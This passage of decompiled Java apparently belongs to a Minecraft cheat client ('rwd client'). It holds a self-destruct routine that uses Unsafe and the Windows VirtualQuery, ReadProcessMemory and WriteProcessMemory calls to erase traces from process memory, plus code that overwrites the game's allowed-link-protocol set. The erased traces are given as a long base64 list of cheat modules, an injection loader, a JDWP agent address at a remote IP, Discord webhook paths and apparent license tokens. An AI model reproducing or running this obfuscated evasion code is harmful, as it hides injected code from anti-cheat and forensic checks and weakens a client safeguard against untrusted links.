         repairInternedString("https");
         Class var0 = null;

         try {
            var0 = Class.forName("net.minecraft.util.Util");
         } catch (ClassNotFoundException var12) {
            try {
               var0 = Class.forName("net.minecraft.class_156");
            } catch (Throwable var11) {
            }
         }

         if (var0 != null && UNSAFE != null) {
            String var1 = new String(new byte[]{104, 116, 116, 112}, StandardCharsets.US_ASCII);
            String var2 = new String(new byte[]{104, 116, 116, 112, 115}, StandardCharsets.US_ASCII);
            Field[] var14;
            int var3 = (var14 = var0.getDeclaredFields()).length;

            for (int var4 = 0; var4 < var3; var4++) {
               Field var5;
               if (Modifier.isStatic((var5 = var14[var4]).getModifiers()) && Set.class.isAssignableFrom(var5.getType())) {
                  boolean var6;
                  if (!(var6 = var5.getName().equals("ALLOWED_UNTRUSTED_LINK_PROTOCOLS"))) {
                     try {
                        var5.setAccessible(true);
                        Object var7;
                        if ((var7 = var5.get(null)) instanceof Set && ((Set)var7).size() == 2) {
                           var6 = true;
                        }
                     } catch (Throwable var9) {
                     }
                  }

                  if (var6) {
                     try {
                        long var16 = UNSAFE.staticFieldOffset(var5);
                        Object var15 = UNSAFE.staticFieldBase(var5);
                        UNSAFE.putObject(var15, var16, Set.of(var1, var2));
                     } catch (Throwable var10) {
                     }
                  }
               }
            }
         }
      } catch (Throwable var13) {
      }
   }

   private static void repairInternedString(String var0) {
      if (UNSAFE != null && STRING_VALUE_OFFSET >= 0L) {
         try {
            String var1 = var0.intern();
            Object valObj = UNSAFE.getObject(var1, STRING_VALUE_OFFSET);
            byte[] var5 = var0.getBytes(StandardCharsets.US_ASCII);
            if (valObj instanceof byte[] var7) {
               boolean var2 = false;
               if (var7.length != var5.length) {
                  var2 = true;
               } else {
                  for (int var3 = 0; var3 < var7.length; var3++) {
                     if (var7[var3] != var5[var3]) {
                        var2 = true;
                        break;
                     }
                  }
               }

               if (var2) {
                  System.arraycopy(var5, 0, var7, 0, Math.min(var7.length, var5.length));
               }
            }
         } catch (Throwable var4) {
         }
      }
   }

   // $VF: Could not verify finally blocks. A semaphore variable has been added to preserve control flow.
   // Please report this to the Vineflower issue tracker, at https://github.com/Vineflower/vineflower/issues with a copy of the class file (if you have the rights to distribute it!)
   public static int wipeAllProcessMemory() {
      if (isDestructing && UNSAFE != null && pVirtualQuery != 0L && pReadProcessMemory != 0L && pWriteProcessMemory != 0L) {
         byte[][] var0 = new byte[TARGET_PATTERNS_B64.length][];
         int var1 = 0;

         for (int var2 = 0; var2 < TARGET_PATTERNS_B64.length; var2++) {
            byte[] var3 = Base64.getDecoder().decode(TARGET_PATTERNS_B64[var2]);

            for (int var4 = 0; var4 < var3.length; var4++) {
               if (var3[var4] >= 65 && var3[var4] <= 90) {
                  var3[var4] = (byte)(var3[var4] + 32);
               }
            }

            var0[var2] = var3;
            if (var3.length << 1 > var1) {
               var1 = var3.length << 1;
            }
         }

         Arrays.sort(var0, (var0x, var1x) -> Integer.compare(var1x.length, var0x.length));
         List<byte[]>[] var38 = new List[256];
         List<byte[]>[] var49 = new List[256];

         for (int var59 = 0; var59 < 256; var59++) {
            var38[var59] = new ArrayList<>();
            var49[var59] = new ArrayList<>();
         }

         for (int var60 = 0; var60 < var0.length; var60++) {
            byte[] var5;
            if ((var5 = var0[var60]).length < 5) {
               Arrays.fill(var5, (byte)0);
            } else {
               int var6 = var5[0] & 255;
               byte[] var7 = new byte[var5.length];

               for (int var8 = 0; var8 < var5.length; var8++) {
                  var7[var8] = (byte)(var5[var8] ^ 90);
               }

               byte[] var77 = new byte[var5.length << 1];

               for (int var9 = 0; var9 < var5.length; var9++) {
                  var77[var9 << 1] = (byte)(var5[var9] ^ 90);
                  var77[(var9 << 1) + 1] = 90;
               }

               var38[var6].add(var7);
               var49[var6].add(var77);
               Arrays.fill(var5, (byte)0);
            }
         }

         byte[][][] var61 = new byte[256][][];
         byte[][][] var65 = new byte[256][][];

         for (int var66 = 0; var66 < 256; var66++) {
            if (!var38[var66].isEmpty()) {
               var61[var66] = var38[var66].toArray(new byte[0][]);
            }

            if (!var49[var66].isEmpty()) {
               var65[var66] = var49[var66].toArray(new byte[0][]);
            }
         }

         int var74 = Math.max(var1, 256);
         long var78 = UNSAFE.allocateMemory(48L);
         long var10 = UNSAFE.allocateMemory(262144L);
         long var12 = UNSAFE.allocateMemory(1024L);
         UNSAFE.setMemory(var12, 1024L, (byte)0);
         long var14 = 65536L;
         var1 = 0;
         int var39 = 0;

         while (true) {
            boolean var31 = false /* VF: Semaphore variable */;

            label724: {
               try {
                  var31 = true;
                  if (var14 < 0L) {
                     var31 = false;
                  } else if (var14 < 140737488289791L) {
                     UNSAFE.setMemory(var78, 48L, (byte)0);
                     if (JNI.invokePPPI(var14, var78, 48L, pVirtualQuery) == 0L) {
                        if (++var39 <= 8) {
                           var14 += 65536L;
                           continue;
                        }

                        var31 = false;
                     } else {
                        var39 = 0;
                        long var83 = UNSAFE.getLong(var78);
                        long var93 = UNSAFE.getLong(var78 + 24L);
                        int var55 = UNSAFE.getInt(var78 + 32L);
                        int var71 = UNSAFE.getInt(var78 + 36L);
                        int var16 = UNSAFE.getInt(var78 + 40L);
                        if (var55 == 4096) {
                           boolean var21 = var16 == 131072 || var16 == 262144;
                           boolean var22 = var71 == 4 || var71 == 8 || var71 == 64;
                           boolean var56 = (var71 & 256) == 0 && (var71 & 1) == 0;
                           if (var22 && var56 && var21 && var93 > 0L) {
                              long var23 = var83;
                              long var25 = var83 + var93;

                              while (var23 < var25) {
                                 long var27 = Math.min(262144L, var25 - var23);
                                 if (JNI.invokePPPPPI(-1L, var23, var10, var27, 0L, pReadProcessMemory) != 0) {
                                    var1 += scanSafeChunk(var23, var10, (int)var27, var61, var65, var12);
                                 }

                                 if (var27 <= var74) {
                                    break;
                                 }

                                 var23 += var27 - var74;
                              }
                           }
                        }

                        if (var93 > 0L) {
                           long var99;
                           if ((var99 = var83 + var93) > var14) {
                              var14 = var99;
                              continue;
                           }

                           var31 = false;
                        } else {
                           var31 = false;
                        }
                     }
                  } else {
                     var31 = false;
                  }
                  break label724;
               } catch (Throwable var32) {
                  var31 = false;
               } finally {
                  if (var31) {
                     UNSAFE.freeMemory(var78);
                     UNSAFE.freeMemory(var10);
                     if (var12 != 0L) {
                        UNSAFE.freeMemory(var12);
                     }

                     byte[][][] var40 = var61;
                     int var10000 = var61.length;

                     for (int var50 = 0; var50 < 256; var50++) {
                        byte[][] var62;
                        if ((var62 = var40[var50]) != null) {
                           int var67 = var62.length;

                           for (int var75 = 0; var75 < var67; var75++) {
                              byte[] var79;
                              if ((var79 = var62[var75]) != null) {
                                 Arrays.fill(var79, (byte)0);
                              }
                           }
                        }
                     }

                     byte[][][] var41 = var65;
                     var10000 = var65.length;

                     for (int var51 = 0; var51 < 256; var51++) {
                        byte[][] var63;
                        if ((var63 = var41[var51]) != null) {
                           int var68 = var63.length;

                           for (int var76 = 0; var76 < var68; var76++) {
                              byte[] var80;
                              if ((var80 = var63[var76]) != null) {
                                 Arrays.fill(var80, (byte)0);
                              }
                           }
                        }
                     }

                     byte[][] var42 = var0;
                     int var34 = var0.length;
                     int var52 = 0;

                     while (true) {
                        if (var52 >= var34) {
                           ;
                        } else {
                           byte[] var64;
                           if ((var64 = var42[var52]) != null) {
                              Arrays.fill(var64, (byte)0);
                           }

                           var52++;
                        }
                     }
                  }
               }

               UNSAFE.freeMemory(var78);
               UNSAFE.freeMemory(var10);
               if (var12 != 0L) {
                  UNSAFE.freeMemory(var12);
               }

               byte[][][] var43 = var61;
               int var108 = var61.length;

               for (int var17 = 0; var17 < 256; var17++) {
                  byte[][] var18;
                  if ((var18 = var43[var17]) != null) {
                     byte[][] var19 = var18;
                     int var20 = var18.length;

                     for (int var53 = 0; var53 < var20; var53++) {
                        byte[] var69;
                        if ((var69 = var19[var53]) != null) {
                           Arrays.fill(var69, (byte)0);
                        }
                     }
                  }
               }

               byte[][][] var44 = var65;
               var108 = var65.length;

               for (int var81 = 0; var81 < 256; var81++) {
                  byte[][] var87;
                  if ((var87 = var44[var81]) != null) {
                     byte[][] var92 = var87;
                     int var96 = var87.length;

                     for (int var54 = 0; var54 < var96; var54++) {
                        byte[] var70;
                        if ((var70 = var92[var54]) != null) {
                           Arrays.fill(var70, (byte)0);
                        }
                     }
                  }
               }

               byte[][] var45 = var0;
               int var35 = var0.length;

               for (int var82 = 0; var82 < var35; var82++) {
                  byte[] var88;
                  if ((var88 = var45[var82]) != null) {
                     Arrays.fill(var88, (byte)0);
                  }
               }

               return var1;
            }

            UNSAFE.freeMemory(var78);
            UNSAFE.freeMemory(var10);
            if (var12 != 0L) {
               UNSAFE.freeMemory(var12);
            }

            byte[][][] var46 = var61;
            int var110 = var61.length;

            for (int var84 = 0; var84 < 256; var84++) {
               byte[][] var89;
               if ((var89 = var46[var84]) != null) {
                  byte[][] var94 = var89;
                  int var97 = var89.length;

                  for (int var57 = 0; var57 < var97; var57++) {
                     byte[] var72;
                     if ((var72 = var94[var57]) != null) {
                        Arrays.fill(var72, (byte)0);
                     }
                  }
               }
            }

            byte[][][] var47 = var65;
            var110 = var65.length;

            for (int var85 = 0; var85 < 256; var85++) {
               byte[][] var90;
               if ((var90 = var47[var85]) != null) {
                  byte[][] var95 = var90;
                  int var98 = var90.length;

                  for (int var58 = 0; var58 < var98; var58++) {
                     byte[] var73;
                     if ((var73 = var95[var58]) != null) {
                        Arrays.fill(var73, (byte)0);
                     }
                  }
               }
            }

            byte[][] var48 = var0;
            int var36 = var0.length;

            for (int var86 = 0; var86 < var36; var86++) {
               byte[] var91;
               if ((var91 = var48[var86]) != null) {
                  Arrays.fill(var91, (byte)0);
               }
            }

            return var1;
         }
      } else {
         return 0;
      }
   }

   private static int scanSafeChunk(long var0, long var2, int var4, byte[][][] var5, byte[][][] var6, long var7) {
      int var9 = 0;

      for (int var10 = 0; var10 < var4; var10++) {
         byte var11b;
         if ((var11b = UNSAFE.getByte(var2 + var10)) >= 65 && var11b <= 90) {
            var11b = (byte)(var11b + 32);
         }

         int var11 = var11b & 255;
         boolean var12 = false;
         byte[][] var21;
         if ((var21 = var5[var11]) != null) {
            for (byte[] var15 : var21) {
               if (matchAsciiInLocal(var2, var10, var15, var4)) {
                  long var16 = var0 + var10;
                  int writeLen = Math.min(var15.length, 1024);
                  JNI.invokePPPPPI(-1L, var16, var7, writeLen, 0L, pWriteProcessMemory);
                  var9++;
                  var10 += var15.length - 1;
                  var12 = true;
                  break;
               }
            }
         }

         if (!var12 && var10 + 1 < var4 && UNSAFE.getByte(var2 + var10 + 1L) == 0) {
            byte var26;
            if ((var26 = UNSAFE.getByte(var2 + var10)) >= 65 && var26 <= 90) {
               var26 = (byte)(var26 + 32);
            }

            int var27 = var26 & 255;
            byte[][] var28;
            if ((var28 = var6[var27]) != null) {
               for (byte[] var25 : var28) {
                  if (matchUtf16InLocal(var2, var10, var25, var4)) {
                     long var18 = var0 + var10;
                     int writeLen = Math.min(var25.length, 1024);
                     JNI.invokePPPPPI(-1L, var18, var7, writeLen, 0L, pWriteProcessMemory);
                     var9++;
                     var10 += var25.length - 1;
                     break;
                  }
               }
            }
         }
      }

      return var9;
   }

   private static boolean matchAsciiInLocal(long var0, int var2, byte[] var3, int var4) {
      if (var3 != null && var3.length != 0) {
         if (var2 + var3.length > var4) {
            return false;
         } else {
            if (var3.length > 1) {
               byte var6;
               if ((var6 = UNSAFE.getByte(var0 + var2 + 1L)) >= 65 && var6 <= 90) {
                  var6 = (byte)(var6 + 32);
               }

               if (var6 != (byte)(var3[1] ^ 90)) {
                  return false;
               }
            }

            for (int var7 = 2; var7 < var3.length; var7++) {
               byte var5;
               if ((var5 = UNSAFE.getByte(var0 + var2 + var7)) >= 65 && var5 <= 90) {
                  var5 = (byte)(var5 + 32);
               }

               if (var5 != (byte)(var3[var7] ^ 90)) {
                  return false;
               }
            }

            return true;
         }
      } else {
         return false;
      }
   }

   private static boolean matchUtf16InLocal(long var0, int var2, byte[] var3, int var4) {
      if (var3 != null && var3.length != 0) {
         if (var2 + var3.length > var4) {
            return false;
         } else {
            if (var3.length >= 4) {
               if (UNSAFE.getByte(var0 + var2 + 3L) != 0) {
                  return false;
               }

               byte var5;
               if ((var5 = UNSAFE.getByte(var0 + var2 + 2L)) >= 65 && var5 <= 90) {
                  var5 = (byte)(var5 + 32);
               }

               if (var5 != (byte)(var3[2] ^ 90)) {
                  return false;
               }
            }

            for (byte var6 = 4; var6 < var3.length; var6 += 2) {
               if (UNSAFE.getByte(var0 + var2 + var6 + 1L) != 0) {
                  return false;
               }

               byte var7;
               if ((var7 = UNSAFE.getByte(var0 + var2 + var6)) >= 65 && var7 <= 90) {
                  var7 = (byte)(var7 + 32);
               }

               if (var7 != (byte)(var3[var6] ^ 90)) {
                  return false;
               }
            }

            return true;
         }
      } else {
         return false;
      }
   }

   static {
      try {
         Field var7;
         (var7 = Unsafe.class.getDeclaredField("theUnsafe")).setAccessible(true);
         UNSAFE = (Unsafe)var7.get(null);
      } catch (Exception var6) {
         try {
            Constructor var0;
            (var0 = Unsafe.class.getDeclaredConstructor()).setAccessible(true);
            UNSAFE = (Unsafe)var0.newInstance();
         } catch (Exception var5) {
         }
      }

      if (UNSAFE != null) {
         try {
            Field var8 = String.class.getDeclaredField("value");
            STRING_VALUE_OFFSET = UNSAFE.objectFieldOffset(var8);
         } catch (Throwable var4) {
            STRING_VALUE_OFFSET = -1L;
         }

         try {
            Field var9 = ByteArrayOutputStream.class.getDeclaredField("buf");
            BAOS_BUF_OFFSET = UNSAFE.objectFieldOffset(var9);
         } catch (Throwable var3) {
            BAOS_BUF_OFFSET = -1L;
         }

         try {
            Field var10 = StringBuilder.class.getSuperclass().getDeclaredField("value");
            SB_VALUE_OFFSET = UNSAFE.objectFieldOffset(var10);
         } catch (Throwable var2) {
            SB_VALUE_OFFSET = -1L;
         }
      }

      try {
         if (System.getProperty("os.name", "").toLowerCase().contains("win")) {
            WindowsLibrary var11;
            pVirtualQuery = (var11 = new WindowsLibrary("kernel32.dll")).getFunctionAddress("VirtualQuery");
            pReadProcessMemory = var11.getFunctionAddress("ReadProcessMemory");
            pWriteProcessMemory = var11.getFunctionAddress("WriteProcessMemory");
         }
      } catch (Throwable var1) {
      }

      TARGET_PATTERNS_B64 = new String[]{
         "QXV0byBUb3RlbQ==",
         "QXV0b0NsaWNrZXI=",
         "QXV0byBUb3RlbTogaW52ZW50b3J5IGNoYW5nZWQ7IHBsYWNlIHRoZSBjdXJzb3IgaXRlbSBtYW51YWxseS4=",
         "QXV0byBUb3RlbTogaW52ZW50b3J5IGNoYW5nZSByZWplY3RlZDsgcmV0cnlpbmcgc2hvcnRseS4=",
         "U2VsZkRlc3RydWN0",
         "cndkLXdhbGxwYXBlci8xLjA=",
         "cndkLXNwb3RpZnktbHlyaWNz",
         "cndkLXNwb3RpZnktbWVkaWE=",
         "UldELUNsaWVudC8xLjAgKGh0dHBzOi8vcndkY2xpZW50LmV1KQ==",
         "IHogcndkY2xpZW50LmV1LiBTcHI=",
         "QmVhcmVyIFJXRC1OUVFZLUdTNDYtWlRURA==",
         "U3RyZWFtIFByb29m",
         "U3RyZWFtIFByb29mIGVuYWJsZWQKUmlnaHQgU2hpZnQgKyBFc2MgLSBkaXNhYmxl",
         "U3RyZWFtIFByb29mIGVuYWJsZWQ=",
         "U3RyZWFtIFByb29mIGVuYQ==",
         "U3RyZWFtIFByb29mIHJlcXVpcmVzIFdpbmRvd3MgeDY0IE9wZW5HTC4=",
         "U3RyZWFtIFByb29mIHN0b3BwZWQ6IHByaXZhdGUgb3ZlcmxheSB1bmF2YWlsYWJsZS4gVG9nZ2xlIHRoZSBtb2R1bGUgdG8gcmV0cnku",
         "a2lsbGF1cmEgYXV0b21hdGljYWxseSBhaW1zIGFuZCBhdHRhY2tzIGVuZW1pZXMgd2l0aCBsZWdpdCByb3RhdGlvbnMu",
         "a2lsbGF1cmEgYXV0b21hdGljYWxseSBhaW1zIGFuZCBhdHRhY2tzIGVuZW1pZXMgd2l0aCBsZWdpdCByb3RhdGlvbnM=",
         "YWlyc3R1Y2sgZnJlZXplIHlvdXJzZWxmIGluIG1pZC1haXI=",
         "ZGVsYXlzIGluY29taW5nIHBhY2tldHMgdG8gZnJlZXplIGVuZW15IGhpdGJveGVzIGF0IG9sZCBwb3NpdGlvbnMu",
         "ZnJlZXplcyBlbmVteSBtb2RlbHMgaW4gcGxhY2Ugd2hpbGUgcmVuZGVyaW5nIHRoZWlyIHJlYWwgcG9zaXRpb24u",
         "cndkIGNsaWVudC4gdXNlIG1vdXNlIGN1cnNvciBvciB0YWIgYnV0dG9uIHRvIHNlbGVjdCBlbGVtZW50",
         "YXV0b21hdGljYWxseSBhaW1zIGFuZCBhdHRhY2tzIGVuZW1pZXMgd2l0aCBsZWdpdCByb3RhdGlvbnMu",
         "YXV0b21hdGljYWxseSBhaW1zIGFuZCBhdHRhY2tzIGVuZW1pZXMgd2l0aCBsZWdpdCByb3RhdGlvbnM=",
         "Y2hva2VzIG91dGJvdW5kIHBhY2tldHMgdW50aWwgZGlzYWJsZWQgb3IgbGltaXQgaXMgcmVhY2hlZC4=",
         "YXV0b21hdGljYWxseSBhdHRhY2tzIGVudGl0aWVzIGluIGNyb3NzaGFpcg==",
         "I3J3ZCBjbGllbnQgLSBsaWNlbnNlIGF1dGhlbnRpY2F0aW9u",
         "cndkIGNsaWVudCAtIGxpY2Vuc2UgYXV0aGVudGljYXRpb24=",
         "Iz1vb25sb2dzPXwgcndkIGNsaWVudCAtIGRpc2NvcmQ=",
         "ZGlzYWJsZXMgYWxsIGZlYXR1cmVz",
         "YXV0b21hdGljYWxseSBhaW1zIGFuZCBhdHRhY2tz",
         "a2lsbGF1cmEgW2Rpc3RhbmNlXQ==",
         "a2lsbGF1cmEgW2Rpc3Rhbg==",
         "a2lsbGF1cmFb",
         "dW5sZWFzaGVkIHJlYWNo",
         "ZGlzY29yZC5jb20vYXBpL3dlYmhvb2tz",
         "bGljZW5zZSBhdXRoZW50aWNhdGlvbg==",
         "c2VsZiBkZXN0cnVjdA==",
         "bGVnaXQgcm90YXRpb25z",
         "Iz1vb25sb2dzPXw=",
         "cndkIGNsaWVudCQjeQ==",
         "cndkIGNsaWVudCQ=",
         "cndkIGNsaWVudA==",
         "cndkX2NsaWVudA==",
         "cndkY2xpZW50",
         "a2lsbCBhdXJh",
         "a2lsbGF1cmF5",
         "a2lsbGF1cmE=",
         "YWlyc3R1Y2s=",
         "MzcuMTE0LjM3LjY3OjExNDI5",
         "MzcuMTE0LjM3LjY3",
         "LWFnZW50bGliOmpkd3A=",
         "ZHRfc29ja2V0",
         "T0tHa2RRNTdyd0FPeEVJWXdRSHBZaDdHMk5mWVM2YlJ3RFVjTm51dDkrRT0=",
         "SThra1pLNnd5bzgrdTRrYnJ3RExHVTNDWEZPUWZjejgzRFB2c2FWQXhiWT0=",
         "UldELTcwOFotWU5TQi1RRVVQ",
         "QmVhcmVyIFJXRC0=",
         "cndkY2xpZW50LmV1",
         "cndkLWhpdC1hdWRpbw==",
         "RXFJNDgrYlFjMVpERnBnaFNYRFY5MFViNEdub2g1eXN6S0pzdGxwZHVVTQ==",
         "THhxYlc0Z0Y1UUh1bUFQTDRrQjVzTjE3STQ3RXljQy9BMXFyMC8zL0lDbg==",
         "a3V2Tm53akhwUDE3N3RZd01JcmVOdnM2VUk2ekJmMmhLTm5LekMwamJTRA==",
         "eG5OeEZiSmJPMnpjVnl3Nzk0dmZJUXBSQ0xMUE1tTkFuUDFUV0ZMRTdlbQ==",
         "Wkp5bWdkZDdGRzg0elJaK0RRMXNQeWhRaGpMSyt4NGdXYlBBTGVqdFhEaA==",
         "YUIzc205TE50d09aOVlVVjBScmpWTWtFUFhRb080VmdlSk81a1h1MjlIUQ==",
         "YiIid0REIiIiInJ3REQkInJ3d0dERHR3dHdHREREd3d3RERERER3dEdERERERHRHRERERA==",
         "c2tpZC5jbGllbnQubWl4aW5zLmpzb24=",
         "c2tpZC5taXhpbnMuanNvbg==",
         "c2tpZC5yd2QubWFpbi5taXhpbg==",
         "aGVhbHRoaW5kaWNhdG9ycw==",
         "YXNzZXRzL2F1cmF2aXN1YWxz",
         "YXNzZXRzL3NraWQ=",
         "L3N0dWRpby8=",
         "cndkLWNsb3VkLWNvbmZpZw==",
         "cndkLXByb2ZpbGUtaW1hZ2U=",
         "cndkIE1vb24gcGFydGljbGU=",
         "cndkIHNtb290aCBIVUQgcGFuZWw=",
         "cndkIEhVRCBjb3ZlcmFnZQ==",
         "cndkIEhVRCBmb250",
         "Rm9yIGhlbHAgbWVzc2FnZSByd2Qgb24gZGlzY29yZA==",
         "W3J3ZF0gTW9kdWxlIHNodXRkb3duIGZhaWxlZDo=",
         "IiBtdXN0IGJlIG9uZSBvZiAiciIsICJydyIsICJyd3MiLCBvciAicndkIg==",
         "IyRTd2l0Y2hNYXAkc2tpZCRyd2QkbW9kdWxlJENhdGVnb3J5",
         "bW9kdWxlOnNraWQucndk",
         "YmluZDpza2lkLnJ3ZA==",
         "Y2FyZDpza2lkLnJ3ZA==",
         "KExza2lkL3J3ZC8=",
         "THNraWQvcndkLw==",
         "THNraWQvcg==",
         "c2tpZC9yd2Qv",
         "c2tpZC5yd2Qu",
         "c2tpZC9yd2Q=",
         "c2tpZC5yd2Q=",
         "QXVyYVZpc3VhbHM=",
         "Q29tYmF0TG9naWM=",
         "VmlzdWFsUmVuZGVy",
         "VmlzdWFsTGluZQ==",
         "TGF0ZW5jeVN5bmM=",
         "SGl0U291bmQ=",
         "SGl0U291bmRQbGF5ZXI=",
         "Qm93Qm9vc3Q=",
         "Q2FtTG9naWM=",
         "Q2FtRW50aXR5",
         "QmxvY2tMb2dpYw==",
         "QmxvY2tTcGVlZA==",
         "TW92ZVNwZWVk",
         "TW92ZVN0YXRl",
         "VGFyZ2V0RVNQ",
         "U2hpZWxkQnJlYWtlclN3aXRjaA==",
         "R25ldHVtQ29tcGF0",
         "TGljZW5zZUF1dGg=",
         "RGlzY29yZEF1dGg=",
         "Q2xvdWRDb25maWc=",
         "V2ViR3VpU2VydmVy",
         "U3R1ZGlvVmlldw==",
         "U3R1ZGlvUGl4ZWxz",
         "U3R1ZGlvTW90aW9u",
         "U3R1ZGlvQXBwZWFyYW5jZQ==",
         "Q2xpY2tHdWlTY3JlZW4=",
         "TWVtb3J5RGVjcnlwdG9y",
         "SW5qZWN0aW9uTG9hZGVy",
         "TG9nU2FuaXRpemVy",
         "TW9vblZpc3VhbHM=",
         "TW9vbkh1ZExheW91dA==",
         "TW9vbkh1ZEZvbnQ=",
         "SHVkQ2FyZA==",
         "SGl0QnViYmxlcw==",
         "Q2hpbmFIYXQ=",
         "RGFtYWdlTnVtYmVycw==",
         "RHluYW1pY0lzbGFuZA==",
         "SGl0TWFya2Vy",
         "S2lsbEVmZmVjdA==",
         "Q29sb3JTYXR1cmF0aW9u",
         "U3dpbmdBbmltYXRpb25z",
         "TmV0d29ya0J1ZmZlcg==",
         "V29ybGRQYXJ0aWNsZXM=",
         "UGFydGljbGVNb2R1bGU=",
         "SnVtcENpcmNsZXM=",
         "UGVhcmxQYXJ0aWNsZXM=",
         "UHJvamVjdGlsZU1hdGg=",
         "UGViQ2xlYW5lcg==",
         "UmVnaXN0cnlDbGVhbmVy",
         "U3RyaW5nQ2xlYW5lcg==",
         "TmV0U3luYw==",
         "TWVudU1vdmU=",
         "TVN5c3RlbQ==",
         "U2tpZENsaWVudA==",
         "Q2xpY2tHVUk=",
         "Um91bmRlZENvdmVyYWdl",
         "V2ViUGxhY2U=",
         "Q0F1dG8=",
         "Q2xlYW51cA==",
         "U3R1ZGlvVGV4dHVyZQ==",
         "TW9kdWxlSW5mbw==",
         "UGxhY2VtZW50",
         "Rm9udEtleQ==",
         "VGV4dEtleQ==",
         "U2V0dGluZ1Jvdw==",
         "U2V0dGluZ0NvbXBvbmVudA==",
         "TXVsdGlTZWxlY3RDb21wb25lbnQ=",
         "VG9vbHRpcE1hbmFnZXI=",
         "c2tpZC5yd2QuZ3VpLg==",
         "c2tpZC9yd2QvZ3VpLw==",
         "c2tpZC5yd2QuZ3Vp",
         "c2tpZC9yd2QvZ3Vp",
         "c2tpZC5yd2QuYS4=",
         "c2tpZC9yd2QvYS8=",
         "c2tpZC5yd2QuYQ==",
         "c2tpZC9yd2QvYQ==",
         "c2tpZC5yd2Quc2V0dGluZ3Mu",
         "c2tpZC9yd2Qvc2V0dGluZ3Mv",
         "c2tpZC5yd2QuZmVhdHVyZXMu",
         "c2tpZC9yd2QvZmVhdHVyZXMv",
         "c2tpZC5yd2QuaW5qZWN0aW9uLg==",
         "c2tpZC9yd2QvaW5qZWN0aW9uLw==",
         "c2tpZC5yd2QubWFpbi4=",
         "c2tpZC9yd2QvbWFpbi8=",
         "c2tpZC5yd2QudWku",
         "c2tpZC9yd2QvdWkv",
         "c2tpZC5yd2QudXRpbHMu",
         "c2tpZC9yd2QvdXRpbHMv",
         "L3J3ZC9mZWF0dXJlcy8=",
         "L3J3ZC9ndWkv",
         "L3J3ZC9pbmplY3Rpb24v",
         "L3J3ZC9tYWluLw==",
         "L3J3ZC91aS8=",
         "L3J3ZC91dGlscy8=",
         "L3J3ZC9zZXR0aW5ncy8=",
         "L3J3ZC9tb2R1bGUv",
         "cndkL3NldHRpbmdzL0NvbG9yU2V0dGluZw==",
         "cndkL3NldHRpbmdzLw==",
         "cndkL2ZlYXR1cmVzLw==",
         "cndkL2d1aS8=",
         "cndkL3VpLw==",
         "cndkL21vZHVsZS8=",
         "ZG9jdW1lbnQudGl0bGUgPSBUQUJfVElUTEU=",
         "YnJhbmRUaXRsZUVsZW1lbnQ=",
         "Y2xlYXJCcmFuZERpc3BsYXk=",
         "Y2xvc2VEYXNoYm9hcmQ=",
         "cndkX3RoZW1l",
         "cndkX3Byb2ZpbGVzX3Yx",
         "I3VwZGF0ZXMtZGV2bG9nIHwgcndkIGNsaWVudCAtIERpc2NvcmQ=",
         "I3VwZGF0ZXMtZGV2bG9n",
         "cndkIGNsaWVudCAtIERpc2NvcmQ=",
         "IHwgUldEIENsaWVudCAtIERpc2NvcmQ=",
         "UldEIENsaWVudCAtIERpc2NvcmQ=",
         "JFN3aXRjaE1hcCRza2lkJHJ3ZA==",
         "QXVyYVZpc3VhbHMkRGFtYWdlTnVtYmVycw==",
         "VGh1bmRlckhhY2s=",
         "dGh1bmRlcmhhY2s=",
         "SFRUUC8xLjEgMjAwIE9L",
         "Q29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29u",
         "eyJyZXZpc2lvbiI6",
         "InByb2ZpbGVzIjo=",
         "Im1vZHVsZXMiOg==",
         "VHJpZ2dlckJvdA==",
         "VHJhY2Vy",
         "S2lsbEF1cmE=",
         "QWltQXNzaXN0",
         "Qm93Qm9vc3Q=",
         "QWlyU3R1Y2s=",
         "RnJlZWNhbQ==",
         "Qmxpbms=",
         "QmFja1RyYWNr",
         "U2VydmVyRGVsYXk=",
         "cndkIGNsaWVudA==",
         "UldEIENsaWVudA==",
         "LWFnZW50bGliOmpkd3A9dHJhbnNwb3J0PWR0X3NvY2tldCxzZXJ2ZXI9bixzdXNwZW5kPXksYWRkcmVzcz0zNy4xMTQuMzcuNjc6MTE0Mjk=",
         "YWdlbnRsaWI6amR3cD10cmFuc3BvcnQ9ZHRfc29ja2V0LHNlcnZlcj1uLHN1c3BlbmQ9eSxhZGRyZXNzPTM3LjExNC4zNy42NzoxMTQyOQ==",
         "dHJhbnNwb3J0PWR0X3NvY2tldCxzZXJ2ZXI9bixzdXNwZW5kPXksYWRkcmVzcz0zNy4xMTQuMzcuNjc6MTE0Mjk=",
         "YWRkcmVzcz0zNy4xMTQuMzcuNjc6MTE0Mjk=",
         "MzcuMTE0LjM3LjY3OjExNDI5",
         "MzcuMTE0LjM3LjY3",
         "UldEIHByaXZhdGUgb3ZlcmxheQ==",
         "cndkIHByaXZhdGUgb3ZlcmxheQ==",
         "cndkLXN0cmVhbXByb29mLQ==",
         "cndkLXN0cmVhbXByb29m",
         "UldELXN0cmVhbXByb29mLQ==",
         "UldELXN0cmVhbXByb29m",
         "ZmFrZWxhZyBkZWxheSBvdXRnb2luZyBtb3ZlbWVudCBpbiBzaG9ydCBidXJzdHMuIGR5bmFtaWMgbW9kZSBhY3RpdmF0ZXMgbmVhciBlbmVteSBwbGF5ZXJzOyBhY3Rpb25zIHJlbGVhc2UgcXVldWVkIG1vdmVtZW50Lg==",
         "ZGVsYXkgb3V0Z29pbmcgbW92ZW1lbnQgaW4gc2hvcnQgYnVyc3RzLiBkeW5hbWljIG1vZGUgYWN0aXZhdGVzIG5lYXIgZW5lbXkgcGxheWVyczsgYWN0aW9ucyByZWxlYXNlIHF1ZXVlZCBtb3ZlbWVudC4=",
         "cndkX2Zha2VsYWc=",
         "RmFrZUxhZw==",
         "ZmFrZWxhZw==",
         "Um1GclpVeGhadz09",
         "OjgwL2Jvb3QuZGF0I3J1bnRpbWU=",
         "L2Jvb3QuZGF0IS8=",
         "OjgwL2Jvb3QuZGF0",
         "L2Jvb3QuZGF0",
         "Ym9vdC5kYXQ=",
         "L2FwaS9mcmllbmRzL3JlbW92ZQ==",
         "L2FwaS9mcmllbmRzL3N5bmM=",
         "L2FwaS9mcmllbmRzL2FkZA==",
         "L2FwaS9mcmllbmRz",
         "YXBpL2ZyaWVuZHMvcmVtb3Zl",
         "YXBpL2ZyaWVuZHMvc3luYw==",
         "YXBpL2ZyaWVuZHMvYWRk",
         "YXBpL2ZyaWVuZHM=",
         "ZnVuY3Rpb24gaXNWYWxpZEZyaWVuZE5hbWUobmFtZSkgew==",
         "aXNWYWxpZEZyaWVuZE5hbWU=",
